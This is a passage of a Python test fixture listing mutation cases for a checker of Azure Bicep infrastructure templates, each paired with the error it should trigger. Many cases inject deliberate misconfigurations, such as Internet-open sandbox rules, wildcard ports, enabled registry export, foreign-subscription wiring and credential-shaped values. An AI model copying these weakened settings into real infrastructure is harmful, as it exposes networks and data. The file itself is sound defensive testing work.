        "resource_inventory", r"resource types drifted: unexpected \['Microsoft.ContainerRegistry/registries/scopeMaps', "
                              r"'Microsoft.ContainerRegistry/registries/tokens'\]"),
    "acr-acrpull-on-sandbox-registry": (
        "modules/acr.bicep", "    scope: registry\n", "    scope: sandboxRegistry\n",
        "role_assignments", r"role assignment not scoped to the registry: .*sandboxName"),
    # Removals comment a block out (/* ... */), so they take two edits.
    "acr-private-endpoint-removed": (
        _Edits((("modules/acr.bicep", "resource privateEndpoint 'Microsoft.Network/privateEndpoints@2024-05-01' = {",
                 "/* private endpoint and its DNS zone group removed\n"
                 "resource privateEndpoint 'Microsoft.Network/privateEndpoints@2024-05-01' = {"),
                ("modules/acr.bicep", "output id string = registry.id", "*/\noutput id string = registry.id"))),
        None, None,
        "private_link", r"expected 2 private endpoints in the tree, got 0"),
    "decoy-acr-pe-targets-other-registry": (
        _Decoy("modules/acr.bicep"), "          privateLinkServiceId: registry.id",
        "          privateLinkServiceId: '/subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups/"
        "rg-other/providers/Microsoft.ContainerRegistry/registries/acrother'",
        "private_link", r"private endpoint does not target the registry: /subscriptions/.*/registries/acrother"),
    "decoy-acr-pe-other-group-id": (
        _Decoy("modules/acr.bicep"), "          privateLinkServiceId: registry.id\n          groupIds: [\n            'registry'\n",
        "          privateLinkServiceId: registry.id\n          groupIds: [\n            'registry_data_westeurope'\n",
        "private_link", r"gateway private endpoint groupIds drifted: \['registry_data_westeurope'\]"),
    "decoy-acr-export-enabled": (
        _Decoy("modules/acr.bicep"),
        "    // endpoint serves the regional data endpoint either way.\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'\n    networkRuleBypassOptions: 'None'\n    zoneRedundancy: 'Disabled'\n"
        "    policies: {\n      exportPolicy: {\n        status: 'disabled'",
        "    // endpoint serves the regional data endpoint either way.\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'\n    networkRuleBypassOptions: 'None'\n    zoneRedundancy: 'Disabled'\n"
        "    policies: {\n      exportPolicy: {\n        status: 'enabled'",
        "registry", r"gateway registry export policy is not disabled: \{'exportPolicy': \{'status': 'enabled'\}\}"),
    "decoy-acr-pe-ip-configs-removed": (
        _Decoy("modules/acr.bicep"),
        "    // Static IPs for both members of the `registry` group (the gateway NSG and the private-endpoint NSG "
        "allow exactly these).\n"
        "    ipConfigurations: [\n      {\n        name: 'registry'\n        properties: {\n"
        "          groupId: 'registry'\n          memberName: 'registry'\n          privateIPAddress: registryEndpointIp\n"
        "        }\n      }\n      {\n        name: 'registry-data'\n        properties: {\n"
        "          groupId: 'registry'\n          memberName: 'registry_data_${location}'\n"
        "          privateIPAddress: registryDataEndpointIp\n        }\n      }\n    ]\n", "",
        "private_link", r"gateway private endpoint properties drifted: \['privateLinkServiceConnections', 'subnet'\]"),
    "decoy-acr-pe-extra-ip-config": (
        _Decoy("modules/acr.bicep"), "          privateIPAddress: registryDataEndpointIp\n        }\n      }\n",
        "          privateIPAddress: registryDataEndpointIp\n        }\n      }\n      {\n        name: 'extra'\n"
        "        properties: {\n          groupId: 'registry'\n          memberName: 'registry_data_westeurope'\n"
        "          privateIPAddress: '10.40.1.6'\n        }\n      }\n",
        "private_link", r"gateway private endpoint IP configurations drifted: .*'10\.40\.1\.6'"),
    "decoy-acr-pe-member-name-changed": (
        _Decoy("modules/acr.bicep"), "          memberName: 'registry_data_${location}'\n          privateIPAddress: registryDataEndpointIp\n",
        "          memberName: 'registry_data_westeurope'\n          privateIPAddress: registryDataEndpointIp\n",
        "private_link", r"gateway private endpoint IP configurations drifted: .*'registry_data_westeurope'"),
    "acr-pe-ips-swapped": (
        _Edits((("modules/acr.bicep", "privateIPAddress: registryEndpointIp\n", "privateIPAddress: registryDataEndpointIpSWAP\n"),
                ("modules/acr.bicep", "privateIPAddress: registryDataEndpointIp\n", "privateIPAddress: registryEndpointIp\n"),
                ("modules/acr.bicep", "registryDataEndpointIpSWAP", "registryDataEndpointIp"))), None, None,
        "private_link", r"gateway private endpoint IP configurations drifted: .*'memberName': 'registry', 'privateIPAddress': "
                        r"\"\[parameters\('registryDataEndpointIp'\)\]\""),
    "decoy-acr-pe-manual-connection": (
        _Decoy("modules/acr.bicep"),
        "    privateLinkServiceConnections: [\n      {\n        name: 'registry'\n        properties: {\n"
        "          privateLinkServiceId: registry.id",
        "    manualPrivateLinkServiceConnections: []\n    privateLinkServiceConnections: [\n      {\n"
        "        name: 'registry'\n        properties: {\n          privateLinkServiceId: registry.id",
        "private_link", r"gateway private endpoint properties drifted: .*'manualPrivateLinkServiceConnections'"),
    # WI#24: the sandbox registry's endpoint, IPs and zone group are pinned like the gateway's.
    "decoy-acr-sandbox-pe-targets-gateway-registry": (
        _Decoy("modules/acr.bicep"), "          privateLinkServiceId: sandboxRegistry.id",
        "          privateLinkServiceId: registry.id",
        "private_link", r"sandbox private endpoint does not target the registry: "),
    "acr-sandbox-pe-on-gateway-endpoint-ips": (
        _Edits((("modules/acr.bicep", "privateIPAddress: sandboxRegistryEndpointIp\n", "privateIPAddress: registryEndpointIp\n"),
                ("modules/acr.bicep", "privateIPAddress: sandboxRegistryDataEndpointIp\n",
                 "privateIPAddress: registryDataEndpointIp\n"))), None, None,
        "private_link", r"sandbox private endpoint IP configurations drifted: .*registryEndpointIp"),
    "decoy-acr-sandbox-dns-zone-group-other-zone": (
        _Decoy("modules/acr.bicep"),
        "  parent: sandboxPrivateEndpoint\n  name: 'default'\n  properties: {\n    privateDnsZoneConfigs: [\n      {\n"
        "        name: 'privatelink-azurecr-io'\n        properties: {\n          privateDnsZoneId: privateDnsZone.id",
        "  parent: sandboxPrivateEndpoint\n  name: 'default'\n  properties: {\n    privateDnsZoneConfigs: [\n      {\n"
        "        name: 'privatelink-azurecr-io'\n        properties: {\n          privateDnsZoneId: '/subscriptions/"
        "00000000-0000-0000-0000-000000000000/resourceGroups/rg-other/providers/Microsoft.Network/privateDnsZones/"
        "privatelink.azurecr.io'",
        "private_link", r"sandbox private DNS zone group drifted: .*rg-other"),
    "acr-dns-zone-unlinked": (
        _Edits((("modules/acr.bicep", "resource vnetLink 'Microsoft.Network/privateDnsZones/virtualNetworkLinks@2024-06-01'",
                 "/* VNet link removed\nresource vnetLink 'Microsoft.Network/privateDnsZones/virtualNetworkLinks@2024-06-01'"),
                ("modules/acr.bicep", "resource privateEndpoint 'Microsoft.Network/privateEndpoints@2024-05-01'",
                 "*/\nresource privateEndpoint 'Microsoft.Network/privateEndpoints@2024-05-01'"))),
        None, None,
        "private_link", r"privatelink\.azurecr\.io zone has 0 VNet links"),
    "decoy-acr-dns-auto-registration": (
        _Decoy("modules/acr.bicep"), "    registrationEnabled: false", "    registrationEnabled: true",
        "private_link", r"private DNS zone link drifted: .*'registrationEnabled': True"),
    "decoy-acr-dns-zone-renamed": (
        _Decoy("modules/acr.bicep"), "  name: 'privatelink.azurecr.io'", "  name: 'privatelink.example.com'",
        "private_link", r"expected one privatelink\.azurecr\.io zone in the tree, got 0"),
    "decoy-acr-dns-zone-group-other-zone": (
        _Decoy("modules/acr.bicep"),
        "  parent: privateEndpoint\n  name: 'default'\n  properties: {\n    privateDnsZoneConfigs: [\n      {\n"
        "        name: 'privatelink-azurecr-io'\n        properties: {\n          privateDnsZoneId: privateDnsZone.id",
        "  parent: privateEndpoint\n  name: 'default'\n  properties: {\n    privateDnsZoneConfigs: [\n      {\n"
        "        name: 'privatelink-azurecr-io'\n        properties: {\n          privateDnsZoneId: '/subscriptions/"
        "00000000-0000-0000-0000-000000000000/resourceGroups/rg-other/providers/Microsoft.Network/privateDnsZones/"
        "privatelink.azurecr.io'",
        "private_link", r"gateway private DNS zone group drifted: .*rg-other"),
    "decoy-acr-registry-global-location": (
        _Decoy("modules/acr.bicep"), "  name: name\n  location: location\n", "  name: name\n  location: globalLocation\n",
        "placement", r"resource placed outside swedencentral: \[parameters\('name'\)\] "
                     r"location=\[variables\('globalLocation'\)\]"),
    "decoy-acr-pe-literal-global-location": (
        _Decoy("modules/acr.bicep"), "  name: 'pe-${name}'\n  location: location\n",
        "  name: 'pe-${name}'\n  location: 'global'\n",
        "placement", r"resource placed outside swedencentral: .*pe-.* location=global"),
    "decoy-acr-dns-zone-in-region": (
        _Decoy("modules/acr.bicep"), "  name: 'privatelink.azurecr.io'\n  location: globalLocation\n",
        "  name: 'privatelink.azurecr.io'\n  location: location\n",
        "placement", r"resource placed outside global: privatelink\.azurecr\.io location=\[variables\('location'\)\]"),
    "decoy-acr-identity-lookup-in-other-rg": (
        _Decoy("modules/acr.bicep"), "    name: identityName\n",
        "    name: identityName\n    scope: resourceGroup('rg-other')\n",
        "role_assignments", r"identity lookup drifted: .*'resourceGroup'"),
    "decoy-law-local-auth-enabled": (
        _Decoy("modules/logAnalytics.bicep"), "      disableLocalAuth: true", "      disableLocalAuth: false",
        "workspace", r"workspace local auth is not disabled: features=\{'disableLocalAuth': False\}"),
    "decoy-law-sku-changed": (
        _Decoy("modules/logAnalytics.bicep"), "      name: 'PerGB2018'", "      name: 'Standalone'",
        "workspace", r"workspace SKU drifted: \{'name': 'Standalone'\}"),
    "decoy-law-short-retention": (
        _Decoy("modules/logAnalytics.bicep"), "@minValue(30)\nparam retentionInDays int = 30", "param retentionInDays int = 7",
        "workspace", r"workspace retention drifted: .*'defaultValue': 7"),
    "decoy-law-public-query-access": (
        _Decoy("modules/logAnalytics.bicep"), "    features: {",
        "    publicNetworkAccessForQuery: 'Enabled'\n    features: {",
        "workspace", r"workspace properties drifted: .*'publicNetworkAccessForQuery'"),
    "decoy-law-region-elsewhere": (
        _Decoy("modules/logAnalytics.bicep"), "  name: name\n  location: location\n", "  name: name\n  location: 'westeurope'\n",
        "placement", r"resource placed outside swedencentral: .*location=westeurope"),
    "decoy-law-list-keys-output": (
        _Decoy("modules/logAnalytics.bicep"), _APPEND, _LIST_KEYS_OUTPUT,
        "credentials", r"compiled template calls list\*\(\)"),
    "decoy-law-credential-value": (
        _Decoy("modules/logAnalytics.bicep"), _APPEND, _CREDENTIAL_VALUE_OUTPUT,
        "credentials", r"credential-shaped value: InstrumentationKey="),
    "decoy-env-zone-redundant": (
        _Decoy("modules/containerAppsEnv.bicep"), "    zoneRedundant: false", "    zoneRedundant: true",
        "environment", r"environment zone redundancy drifted: True"),
    "decoy-env-dedicated-workload-profile": (
        _Decoy("modules/containerAppsEnv.bicep"), "        workloadProfileType: 'Consumption'\n      }\n",
        "        workloadProfileType: 'Consumption'\n      }\n      {\n        name: 'big'\n"
        "        workloadProfileType: 'D32'\n        minimumCount: 1\n        maximumCount: 3\n      }\n",
        "environment", r"workload profiles drifted: \['Consumption', 'D32'\]"),
    "decoy-env-log-analytics-destination": (
        _Decoy("modules/containerAppsEnv.bicep"), "      destination: 'azure-monitor'",
        "      destination: 'log-analytics'",
        "environment", r"app logs configuration drifted: \{'destination': 'log-analytics'\}"),
    "decoy-env-custom-domain": (
        _Decoy("modules/containerAppsEnv.bicep"), "    zoneRedundant: false",
        "    zoneRedundant: false\n    customDomainConfiguration: {\n      dnsSuffix: 'example.invalid'\n    }",
        "environment", r"environment properties drifted: .*'customDomainConfiguration'"),
    "decoy-env-shared-key-property": (
        _Decoy("modules/containerAppsEnv.bicep"), "      destination: 'azure-monitor'\n",
        "      destination: 'azure-monitor'\n      logAnalyticsConfiguration: {\n"
        "        customerId: 'not-a-real-id'\n      }\n",
        "credentials", r"credential-shaped property: customerId"),
    "decoy-env-dapr-instrumentation-key": (
        _Decoy("modules/containerAppsEnv.bicep"), "    zoneRedundant: false",
        "    zoneRedundant: false\n    daprAIInstrumentationKey: 'not-a-real-key'",
        "credentials", r"credential-shaped property: daprAIInstrumentationKey"),
    "decoy-env-system-assigned-identity": (
        _Decoy("modules/containerAppsEnv.bicep"), "  tags: tags\n  properties: {\n    vnetConfiguration",
        "  tags: tags\n  identity: {\n    type: 'SystemAssigned'\n  }\n  properties: {\n    vnetConfiguration",
        "identities", r"resource carries a managed identity block: .*SystemAssigned"),
    "decoy-env-newer-api-version": (
        _Decoy("modules/containerAppsEnv.bicep"), "Microsoft.App/managedEnvironments@2024-03-01",
        "Microsoft.App/managedEnvironments@2025-01-01",
        "resource_inventory", r"apiVersion drifted: Microsoft.App/managedEnvironments@2025-01-01"),
    "decoy-env-diagnostics-switched-off": (
        _Decoy("modules/containerAppsEnv.bicep"), "@2021-05-01-preview' = {", "@2021-05-01-preview' = if (false) {",
        "resource_inventory", r"resource keys drifted: .* sets \['condition'\]"),
    "decoy-identities-federated-credential": (
        _Decoy("modules/identities.bicep"), _APPEND, _FEDERATED_CREDENTIAL,
        "identities", r"identities module declares more than identities: .*federatedIdentityCredentials"),
    "decoy-network-second-address-prefix": (
        _Decoy("modules/network.bicep"), "      addressPrefixes: [\n        vnetAddressPrefix\n      ]",
        "      addressPrefixes: [\n        vnetAddressPrefix\n        '10.99.0.0/16'\n      ]",
        "network", r"VNet address space drifted: .*'10\.99\.0\.0/16'"),
    "decoy-env-platform-reserved-cidr": (
        _Decoy("modules/containerAppsEnv.bicep"), "      internal: true\n",
        "      internal: true\n      platformReservedCidr: '10.41.0.0/16'\n      platformReservedDnsIP: '10.41.0.10'\n",
        "environment", r"environment vnetConfiguration drifted: .*'platformReservedCidr'"),
    # WI#17: image pulls go to the private endpoint only; no registry or storage service tag.
    "decoy-network-acr-service-tag-readded": (
        _Decoy("modules/network.bicep"), "      // ---- Gateway outbound: default deny",
        "      {\n        name: 'AllowPlatformAcrPullOutbound'\n        properties: {\n"
        "          direction: 'Outbound'\n          access: 'Allow'\n          priority: 240\n"
        "          protocol: 'Tcp'\n          sourceAddressPrefix: infraSubnetPrefix\n          sourcePortRange: '*'\n"
        "          destinationAddressPrefix: 'AzureContainerRegistry.SwedenCentral'\n"
        "          destinationPortRange: '443'\n        }\n      }\n      // ---- Gateway outbound: default deny",
        "network", r"nsg-fap-aca-infra Outbound rules drifted: .*'AllowPlatformAcrPullOutbound'"),
    "decoy-network-storage-service-tag-added": (
        _Decoy("modules/network.bicep"), "      // ---- Gateway outbound: default deny",
        "      {\n        name: 'AllowStorageOutbound'\n        properties: {\n"
        "          direction: 'Outbound'\n          access: 'Allow'\n          priority: 250\n"
        "          protocol: 'Tcp'\n          sourceAddressPrefix: infraSubnetPrefix\n          sourcePortRange: '*'\n"
        "          destinationAddressPrefix: 'Storage.SwedenCentral'\n"
        "          destinationPortRange: '443'\n        }\n      }\n      // ---- Gateway outbound: default deny",
        "network", r"nsg-fap-aca-infra Outbound rules drifted: .*'AllowStorageOutbound'"),
    "decoy-network-pe-rule-any-port": (
        _Decoy("modules/network.bicep"),
        "          priority: 150\n          protocol: 'Tcp'\n          sourceAddressPrefix: infraSubnetPrefix\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: registryEndpointIp\n"
        "          destinationPortRange: '443'",
        "          priority: 150\n          protocol: 'Tcp'\n          sourceAddressPrefix: infraSubnetPrefix\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: registryEndpointIp\n"
        "          destinationPortRange: '*'",
        "network", r"Outbound AllowAcrRegistryEndpointOutbound: \(.*'\*'\) != "),
    "decoy-network-pe-rule-whole-vnet": (
        _Decoy("modules/network.bicep"),
        "          priority: 150\n          protocol: 'Tcp'\n          sourceAddressPrefix: infraSubnetPrefix\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: registryEndpointIp\n",
        "          priority: 150\n          protocol: 'Tcp'\n          sourceAddressPrefix: infraSubnetPrefix\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: vnetAddressPrefix\n",
        "network", r"Outbound AllowAcrRegistryEndpointOutbound: .*vnetAddressPrefix.* != "),
    "decoy-network-pe-inbound-any-source": (
        _Decoy("modules/network.bicep"),
        "          priority: 120\n          protocol: 'Tcp'\n          sourceAddressPrefix: infraSubnetPrefix\n",
        "          priority: 120\n          protocol: 'Tcp'\n          sourceAddressPrefix: '*'\n",
        "network", r"Inbound AllowAcrRegistryEndpointInbound: \('Allow', 120, 'Tcp', '\*'"),
    # Subnet order is pinned and the ACA subnet is selected by name: a pure order swap (the
    # private-endpoint subnet block moved first) and a name swap (each subnet carrying the
    # other's name) both fail.
    "network-subnet-order-swapped": (
        _Edits((("modules/network.bicep",
                 "      {\n        // No delegation; NSG and route policies apply to the private endpoints in it.\n"
                 "        name: privateEndpointSubnetName\n        properties: {\n"
                 "          addressPrefix: privateEndpointSubnetPrefix\n          networkSecurityGroup: {\n"
                 "            id: privateEndpointNsg.id\n          }\n          privateEndpointNetworkPolicies: 'Enabled'\n"
                 "        }\n      }\n", ""),
                ("modules/network.bicep", "    subnets: [\n",
                 "    subnets: [\n      {\n        name: privateEndpointSubnetName\n        properties: {\n"
                 "          addressPrefix: privateEndpointSubnetPrefix\n          networkSecurityGroup: {\n"
                 "            id: privateEndpointNsg.id\n          }\n          privateEndpointNetworkPolicies: 'Enabled'\n"
                 "        }\n      }\n"))), None, None,
        "network", r"subnets drifted: \['snet-private-endpoints', 'snet-aca-infra', 'snet-aca-sandbox', 'AzureFirewallSubnet', "
                   r"'AzureFirewallManagementSubnet', 'snet-build'\]"),
    "network-subnet-names-swapped": (
        _Edits((("modules/network.bicep", "        name: subnetName\n        properties: {\n          addressPrefix: infraSubnetPrefix\n",
                 "        name: privateEndpointSubnetName\n        properties: {\n          addressPrefix: infraSubnetPrefix\n"),
                ("modules/network.bicep", "        name: privateEndpointSubnetName\n        properties: {\n"
                 "          addressPrefix: privateEndpointSubnetPrefix\n",
                 "        name: subnetName\n        properties: {\n          addressPrefix: privateEndpointSubnetPrefix\n"),
                )), None, None,
        "network", r"subnets drifted: \['snet-private-endpoints', 'snet-aca-infra', 'snet-aca-sandbox', 'AzureFirewallSubnet', "
                   r"'AzureFirewallManagementSubnet', 'snet-build'\]"),
    # Static endpoint IPs (security LOW-1): the rules target exactly the endpoint's two /32s.
    "decoy-network-pe-rule-whole-pe-subnet": (
        _Decoy("modules/network.bicep"),
        "          priority: 151\n          protocol: 'Tcp'\n          sourceAddressPrefix: infraSubnetPrefix\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: registryDataEndpointIp\n",
        "          priority: 151\n          protocol: 'Tcp'\n          sourceAddressPrefix: infraSubnetPrefix\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: privateEndpointSubnetPrefix\n",
        "network", r"Outbound AllowAcrDataEndpointOutbound: .*privateEndpointSubnetPrefix.* != "),
    "decoy-network-extra-endpoint-ip-rule": (
        _Decoy("modules/network.bicep"), "      // ---- Gateway outbound: ACA platform dependencies",
        (_NSG_OUTBOUND_RULE % ("AllowAcrExtraEndpointOutbound", 152, "infraSubnetPrefix", "'10.40.1.8'"))
        + "      // ---- Gateway outbound: ACA platform dependencies",
        "network", r"nsg-fap-aca-infra Outbound rules drifted: .*'AllowAcrExtraEndpointOutbound'"),
    "decoy-network-extra-subnet": (
        _Decoy("modules/network.bicep"), "          privateEndpointNetworkPolicies: 'Enabled'\n        }\n      }\n",
        "          privateEndpointNetworkPolicies: 'Enabled'\n        }\n      }\n      {\n        name: 'snet-other'\n"
        "        properties: {\n          addressPrefix: '10.40.5.0/27'\n        }\n      }\n",
        "network", r"subnets drifted: \['snet-aca-infra', 'snet-private-endpoints', 'snet-other', 'snet-aca-sandbox', "
                   r"'AzureFirewallSubnet', 'AzureFirewallManagementSubnet', 'snet-build'\]"),
    # WI#24: the sandbox NSG gets no tenant-wide, Entra, Azure Monitor or Internet route (checked on
    # its own, ahead of the exact rule set), and each subnet keeps its own NSG.
    "decoy-network-sandbox-internet-rule": (
        _Decoy("modules/network.bicep"), "      // ---- Sandbox outbound: default deny",
        (_NSG_OUTBOUND_RULE % ("AllowSandboxWebOutbound", 300, "sandboxSubnetPrefix", "'Internet'"))
        + "      // ---- Sandbox outbound: default deny",
        "network", r"sandbox NSG allows a forbidden destination: AllowSandboxWebOutbound -> Internet"),
    "decoy-network-sandbox-azurecloud-rule": (
        _Decoy("modules/network.bicep"), "      // ---- Sandbox outbound: default deny",
        (_NSG_OUTBOUND_RULE % ("AllowSandboxAzureOutbound", 300, "sandboxSubnetPrefix", "'AzureCloud.SwedenCentral'"))
        + "      // ---- Sandbox outbound: default deny",
        "network", r"sandbox NSG allows a forbidden destination: AllowSandboxAzureOutbound -> AzureCloud\.SwedenCentral"),
    "decoy-network-sandbox-entra-rule": (
        _Decoy("modules/network.bicep"), "      // ---- Sandbox outbound: default deny",
        (_NSG_OUTBOUND_RULE % ("AllowSandboxEntraIdOutbound", 220, "sandboxSubnetPrefix", "'AzureActiveDirectory'"))
        + "      // ---- Sandbox outbound: default deny",
        "network", r"sandbox NSG allows a forbidden destination: AllowSandboxEntraIdOutbound -> AzureActiveDirectory"),
    "decoy-network-sandbox-azure-monitor-rule": (
        _Decoy("modules/network.bicep"), "      // ---- Sandbox outbound: default deny",
        (_NSG_OUTBOUND_RULE % ("AllowSandboxMonitorOutbound", 230, "sandboxSubnetPrefix", "'AzureMonitor'"))
        + "      // ---- Sandbox outbound: default deny",
        "network", r"sandbox NSG allows a forbidden destination: AllowSandboxMonitorOutbound -> AzureMonitor"),
    "decoy-network-sandbox-reaches-gateway-registry": (
        _Decoy("modules/network.bicep"), "      // ---- Sandbox outbound: default deny",
        (_NSG_OUTBOUND_RULE % ("AllowSandboxGatewayAcrOutbound", 152, "sandboxSubnetPrefix", "registryEndpointIp"))
        + "      // ---- Sandbox outbound: default deny",
        "network", r"nsg-fap-aca-sandbox Outbound rules drifted: .*'AllowSandboxGatewayAcrOutbound'"),
    "decoy-network-gateway-reaches-sandbox-registry": (
        _Decoy("modules/network.bicep"), "      // ---- Gateway outbound: ACA platform dependencies",
        (_NSG_OUTBOUND_RULE % ("AllowGatewaySandboxAcrOutbound", 152, "infraSubnetPrefix", "sandboxRegistryEndpointIp"))
        + "      // ---- Gateway outbound: ACA platform dependencies",
        "network", r"nsg-fap-aca-infra Outbound rules drifted: .*'AllowGatewaySandboxAcrOutbound'"),
    "decoy-network-sandbox-gateway-rule-whole-vnet": (
        _Decoy("modules/network.bicep"),
        "          priority: 110\n          protocol: 'Tcp'\n          sourceAddressPrefix: sandboxSubnetPrefix\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: gatewayDestinationPrefix\n",
        "          priority: 110\n          protocol: 'Tcp'\n          sourceAddressPrefix: sandboxSubnetPrefix\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: vnetAddressPrefix\n",
        "network", r"nsg-fap-aca-sandbox Outbound AllowGatewayOutbound: .*vnetAddressPrefix.* != "),
    "decoy-network-sandbox-gateway-rule-any-port": (
        _Decoy("modules/network.bicep"),
        "          destinationAddressPrefix: gatewayDestinationPrefix\n          destinationPortRange: '443'\n"
        "        }\n      }\n      // ---- Sandbox outbound: anonymous pulls",
        "          destinationAddressPrefix: gatewayDestinationPrefix\n          destinationPortRange: '*'\n"
        "        }\n      }\n      // ---- Sandbox outbound: anonymous pulls",
        "network", r"nsg-fap-aca-sandbox Outbound AllowGatewayOutbound: .*'\*'\) != "),
    "decoy-network-sandbox-dns-any-port": (
        _Decoy("modules/network.bicep"),
        "          sourceAddressPrefix: sandboxSubnetPrefix\n          sourcePortRange: '*'\n"
        "          destinationAddressPrefix: '168.63.129.16'\n          destinationPortRange: '53'",
        "          sourceAddressPrefix: sandboxSubnetPrefix\n          sourcePortRange: '*'\n"
        "          destinationAddressPrefix: '168.63.129.16'\n          destinationPortRange: '*'",
        "network", r"nsg-fap-aca-sandbox Outbound AllowSandboxAzureDnsOutbound: .*'168\.63\.129\.16', '\*'\) != "),
    "decoy-network-gateway-inbound-from-whole-vnet": (
        _Decoy("modules/network.bicep"),
        "          priority: 140\n          protocol: 'Tcp'\n          sourceAddressPrefix: sandboxSubnetPrefix\n",
        "          priority: 140\n          protocol: 'Tcp'\n          sourceAddressPrefix: vnetAddressPrefix\n",
        "network", r"nsg-fap-aca-infra Inbound AllowSandboxToGatewayInbound: .*vnetAddressPrefix.* != "),
    "decoy-network-pe-nsg-outbound-allowed": (
        _Decoy("modules/network.bicep"), "      // ---- Private-endpoint: default deny, both directions",
        (_NSG_OUTBOUND_RULE % ("AllowEndpointOutbound", 100, "privateEndpointSubnetPrefix", "'Internet'"))
        + "      // ---- Private-endpoint: default deny, both directions",
        "network", r"nsg-fap-private-endpoints Outbound rules drifted: .*'AllowEndpointOutbound'"),
    "decoy-network-pe-nsg-on-sandbox-subnet": (
        _Decoy("modules/network.bicep"),
        "          addressPrefix: sandboxSubnetPrefix\n          networkSecurityGroup: {\n            id: sandboxNsg.id\n",
        "          addressPrefix: sandboxSubnetPrefix\n          networkSecurityGroup: {\n            id: privateEndpointNsg.id\n",
        "network", r"subnet snet-aca-sandbox NSG drifted: .*privateEndpointNsgName"),
    "decoy-network-pe-nsg-on-gateway-subnet": (
        _Decoy("modules/network.bicep"),
        "          addressPrefix: infraSubnetPrefix\n          networkSecurityGroup: {\n            id: nsg.id\n",
        "          addressPrefix: infraSubnetPrefix\n          networkSecurityGroup: {\n            id: privateEndpointNsg.id\n",
        "network", r"subnet snet-aca-infra NSG drifted: .*privateEndpointNsgName"),
    "decoy-network-gateway-nsg-on-sandbox-subnet": (
        _Decoy("modules/network.bicep"),
        "          addressPrefix: sandboxSubnetPrefix\n          networkSecurityGroup: {\n            id: sandboxNsg.id\n",
        "          addressPrefix: sandboxSubnetPrefix\n          networkSecurityGroup: {\n            id: nsg.id\n",
        "network", r"subnet snet-aca-sandbox NSG drifted: .*'nsgName'"),
    "decoy-network-sandbox-subnet-not-delegated": (
        _Decoy("modules/network.bicep"),
        "            id: sandboxNsg.id\n          }\n          delegations: [\n            {\n"
        "              name: 'Microsoft.App.environments'\n              properties: {\n"
        "                serviceName: 'Microsoft.App/environments'\n              }\n            }\n          ]\n",
        "            id: sandboxNsg.id\n          }\n          delegations: []\n",
        "network", r"subnet snet-aca-sandbox delegation drifted: \[\]"),
    "decoy-network-pe-subnet-policies-disabled": (
        _Decoy("modules/network.bicep"), "          privateEndpointNetworkPolicies: 'Enabled'",
        "          privateEndpointNetworkPolicies: 'Disabled'",
        "network", r"private-endpoint subnet drifted: .*'privateEndpointNetworkPolicies': 'Disabled'"),
    "decoy-network-pe-subnet-nsg-detached": (
        _Decoy("modules/network.bicep"),
        "          addressPrefix: privateEndpointSubnetPrefix\n          networkSecurityGroup: {\n"
        "            id: privateEndpointNsg.id\n          }\n",
        "          addressPrefix: privateEndpointSubnetPrefix\n",
        "network", r"private-endpoint subnet drifted: \{'addressPrefix': \S+, 'privateEndpointNetworkPolicies'"),
    # Cross-module wiring in main.bicep.
    "wiring-env-foreign-subnet": (
        "main.bicep", "    infraSubnetId: network.outputs.infraSubnetId\n",
        "    infraSubnetId: '/subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups/rg-other/"
        "providers/Microsoft.Network/virtualNetworks/vnet-other/subnets/snet-open'\n",
        "environment", r"environment subnet is not wired from the network module: /subscriptions/"),
    "wiring-env-second-subnet-output": (
        _Edits((("modules/network.bicep", _APPEND, _OTHER_SUBNET_OUTPUT),
                ("main.bicep", "    infraSubnetId: network.outputs.infraSubnetId\n",
                 "    infraSubnetId: network.outputs.otherSubnetId\n"))), None, None,
        "environment", r"environment subnet output is not the pinned subnet: otherSubnetId"),
    "wiring-env-on-private-endpoint-subnet": (
        "main.bicep", "    infraSubnetId: network.outputs.infraSubnetId\n",
        "    infraSubnetId: network.outputs.privateEndpointSubnetId\n",
        "environment", r"environment subnet output is not the pinned subnet: privateEndpointSubnetId"),
    "wiring-pe-in-aca-subnet": (
        "main.bicep", "    privateEndpointSubnetId: network.outputs.privateEndpointSubnetId\n",
        "    privateEndpointSubnetId: network.outputs.infraSubnetId\n",
        "private_link", r"private endpoint subnet output is not the pinned subnet: infraSubnetId"),
    "wiring-pe-foreign-subnet": (
        "main.bicep", "    privateEndpointSubnetId: network.outputs.privateEndpointSubnetId\n",
        "    privateEndpointSubnetId: '/subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups/rg-other/"
        "providers/Microsoft.Network/virtualNetworks/vnet-other/subnets/snet-open'\n",
        "private_link", r"private endpoint subnet is not wired from the network module: /subscriptions/"),
    "wiring-dns-zone-linked-to-other-vnet": (
        "main.bicep", "    sandboxRegistryDataEndpointIp: sandboxRegistryDataEndpointIp\n    vnetId: network.outputs.vnetId\n",
        "    sandboxRegistryDataEndpointIp: sandboxRegistryDataEndpointIp\n    vnetId: '/subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups/rg-other/"
        "providers/Microsoft.Network/virtualNetworks/vnet-other'\n",
        "private_link", r"private DNS zone is not linked to the PoC VNet: /subscriptions/.*vnet-other"),
    "wiring-dns-zone-linked-to-nsg-output": (
        "main.bicep", "    sandboxRegistryDataEndpointIp: sandboxRegistryDataEndpointIp\n    vnetId: network.outputs.vnetId\n",
        "    sandboxRegistryDataEndpointIp: sandboxRegistryDataEndpointIp\n    vnetId: network.outputs.nsgId\n",
        "private_link", r"private DNS zone is not linked to the PoC VNet: nsgId = "),
    "wiring-endpoint-ip-outside-pe-prefix": (
        "main.bicep", "var registryEndpointIp = cidrHost(privateEndpointSubnetPrefix, 3)",
        "var registryEndpointIp = cidrHost(infraSubnetPrefix, 3)",
        "network", r"registry endpoint IPs drifted: .*cidrHost\(parameters\('infraSubnetPrefix'\), 3\)"),
    "wiring-endpoint-ip-literal-to-pe": (
        "main.bicep", "    privateEndpointSubnetId: network.outputs.privateEndpointSubnetId\n"
        "    registryEndpointIp: registryEndpointIp\n",
        "    privateEndpointSubnetId: network.outputs.privateEndpointSubnetId\n    registryEndpointIp: '10.40.0.4'\n",
